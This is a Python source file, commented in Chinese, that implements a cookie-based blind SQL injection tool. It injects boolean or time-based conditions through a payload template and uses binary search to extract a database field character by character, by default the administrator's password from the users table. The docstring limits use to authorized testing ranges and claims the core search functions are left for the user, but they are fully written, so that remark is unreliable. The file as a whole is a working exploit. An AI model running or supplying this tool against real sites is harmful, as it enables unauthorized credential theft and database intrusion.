# -*- coding: utf-8 -*-
"""Cookie 型盲注引擎：布尔判据 + 时间判据，二分法逐字符提取目标字段。

仅限明确授权的靶场、SRC 范围与自建环境使用。

两个占位符：
- Cookie 模板里的 ``{payload}``：payload 插到这里
- payload 模板里的 ``{condition}``：SQL 条件插到这里
- payload 模板里的 ``{sleep}``（可选）：时间模式下替换成 sleep 秒数

两种判据：
- ``boolean``：页面是否包含成功文本
- ``time``：响应耗时是否超过「基线 + sleep × 阈值系数」

三个核心函数（``ask`` / ``get_length`` / ``get_char``）的二分逻辑由使用者实现。
"""

import functools
import time

import requests


class BlindInjector:
    """一次盲注任务的执行器，一个实例对应一次提取。"""

    INJECT_MARK = "{payload}"
    COND_MARK = "{condition}"
    SLEEP_MARK = "{sleep}"
    MODES = ("boolean", "time")

    def __init__(
        self,
        url: str,
        cookie_template: str,
        payload_template: str = "' AND ({condition})--;",
        mode: str = "boolean",
        success_flag: str = "Welcome back",
        table: str = "users",
        column: str = "password",
        where_clause: str = "username='administrator'",
        sleep_seconds: float = 2.0,
        time_threshold: float = 0.6,
        max_length: int = 80,
        char_min: int = 32,
        char_max: int = 126,
        delay: float = 0.0,
        timeout: float = 10.0,
        retries: int = 2,
        proxy: str = "",
        verbose: bool = False,
    ) -> None:
        self.url = url
        self.cookie_template = cookie_template or ""
        self.payload_template = payload_template or ""
        self.mode = (mode or "boolean").lower()
        self.success_flag = success_flag
        self.table = table
        self.column = column
        self.where_clause = where_clause
        self.sleep_seconds = sleep_seconds
        self.time_threshold = time_threshold
        self.max_length = max_length
        self.char_min = char_min
        self.char_max = char_max
        self.delay = delay
        self.timeout = timeout
        self.retries = retries
        self.proxy = proxy
        self.verbose = verbose

        self.session = requests.Session()
        self.session.headers["User-Agent"] = "RuaSecBox/0.2 (+authorized-testing)"
        if proxy:
            self.session.proxies.update({"http": proxy, "https": proxy})
        else:
            self.session.trust_env = False

        self.requests_sent = 0
        self.errors = 0
        self.baseline = 0.0
        self._stop = False

        if self.mode not in self.MODES:
            raise ValueError(f"不支持的判据类型：{self.mode}")
        if self.INJECT_MARK not in self.cookie_template:
            raise ValueError(f"Cookie 模板里没有找到占位符 {self.INJECT_MARK}")
        if self.COND_MARK not in self.payload_template:
            raise ValueError(f"payload 模板里没有找到占位符 {self.COND_MARK}")

        # 把重试与请求间隔包在 ask 外面，ask 本身的逻辑不动
        self.ask = self._retry_guard(self.ask)

    # ---------------- 外围：重试 / 间隔 / 取消 ----------------
    def _retry_guard(self, fn):
        @functools.wraps(fn)
        def wrapper(*args, **kwargs):
            last_error = None
            for attempt in range(self.retries + 1):
                if self._stop:
                    raise RuntimeError("任务已被取消")
                try:
                    if self.delay:
                        time.sleep(self.delay)
                    self.requests_sent += 1
                    return fn(*args, **kwargs)
                except requests.RequestException as exc:
                    last_error = exc
                    self.errors += 1
                    if attempt < self.retries:
                        time.sleep(0.8 * (attempt + 1))
            raise RuntimeError(f"请求连续失败 {self.retries + 1} 次：{last_error}")

        return wrapper

    def stop(self) -> None:
        self._stop = True

    # ---------------- 请求构造 ----------------
    def _build_cookie(self, condition: str) -> str:
        """把条件依次塞进 payload 模板、再塞进 Cookie 模板。"""
        payload = self.payload_template.replace(self.COND_MARK, condition)
        if self.SLEEP_MARK in payload:
            payload = payload.replace(self.SLEEP_MARK, f"{self.sleep_seconds:g}")
        return self.cookie_template.replace(self.INJECT_MARK, payload)

    # ---------------- 时间判据：基线校准 ----------------
    def calibrate(self, samples: int = 3) -> float:
        """用恒假条件测出基线：纯网络 + 服务器处理的时间。"""
        times = []
        for _ in range(samples):
            cookie = self._build_cookie("1=2")
            t0 = time.time()
            self.session.get(
                self.url,
                headers={"Cookie": cookie},
                timeout=self.timeout,
            )
            times.append(time.time() - t0)
        times.sort()
        self.baseline = times[len(times) // 2]
        if self.verbose:
            print(f"[基线] 采样 {times}，取中位数 {self.baseline:.2f}s")
        return self.baseline

    # ---------------- 核心：二分逻辑 ----------------
    def ask(self, condition):
        cookie = self._build_cookie(condition)
        if not cookie:
            raise RuntimeError("Cookie 模板为空")

        t0 = time.time()
        r = self.session.get(
            self.url,
            headers={"Cookie": cookie},
            timeout=self.timeout,
        )
        elapsed = time.time() - t0

        if self.verbose:
            print(cookie)
            print(r.status_code, len(r.text), f"{elapsed:.2f}s")

        if self.mode == "time":
            threshold = self.baseline + self.sleep_seconds * self.time_threshold
            return elapsed > threshold

        return self.success_flag in r.text

    def get_length(self):
        low, high = 1, self.max_length
        while low < high:
            mid = (low + high) // 2
            condition = f"(SELECT LENGTH({self.column}) FROM {self.table} WHERE {self.where_clause})>{mid}"
            if self.ask(condition):
                low = mid + 1
            else:
                high = mid
        return low

    def get_char(self, pos):
        low, high = self.char_min, self.char_max
        while low < high:
            mid = (low + high) // 2
            condition = f"(SELECT ASCII(SUBSTRING({self.column},{pos},1)) FROM {self.table} WHERE {self.where_clause})>{mid}"
            if self.ask(condition):
                low = mid + 1
            else:
                high = mid
        return chr(low)

    # ---------------- 编排 ----------------
    def run(self, on_progress=None):
        """执行一次完整提取。

        ``on_progress`` 可选，签名为 ``fn(stage, payload_dict)``：
        - ``("calibrate", {"baseline": x})``   仅时间模式
        - ``("length", {"length": n})``
        - ``("char", {"pos": i, "char": c, "password": "..."})``
        - ``("done", {...})``
        """
        self.requests_sent = 0
        self.errors = 0

        if self.mode == "time":
            base = self.calibrate()
            if on_progress:
                on_progress("calibrate", {"baseline": base})

        length = self.get_length()
        if on_progress:
            on_progress("length", {"length": length})

        password = ""
        for pos in range(1, length + 1):
            if self._stop:
                raise RuntimeError("任务已被取消")
            char = self.get_char(pos)
            password += char
            if on_progress:
                on_progress("char", {"pos": pos, "char": char, "password": password})

        summary = {
            "password": password,
            "length": length,
            "requests": self.requests_sent,
            "errors": self.errors,
            "baseline": self.baseline,
        }
        if on_progress:
            on_progress("done", summary)
        return summary
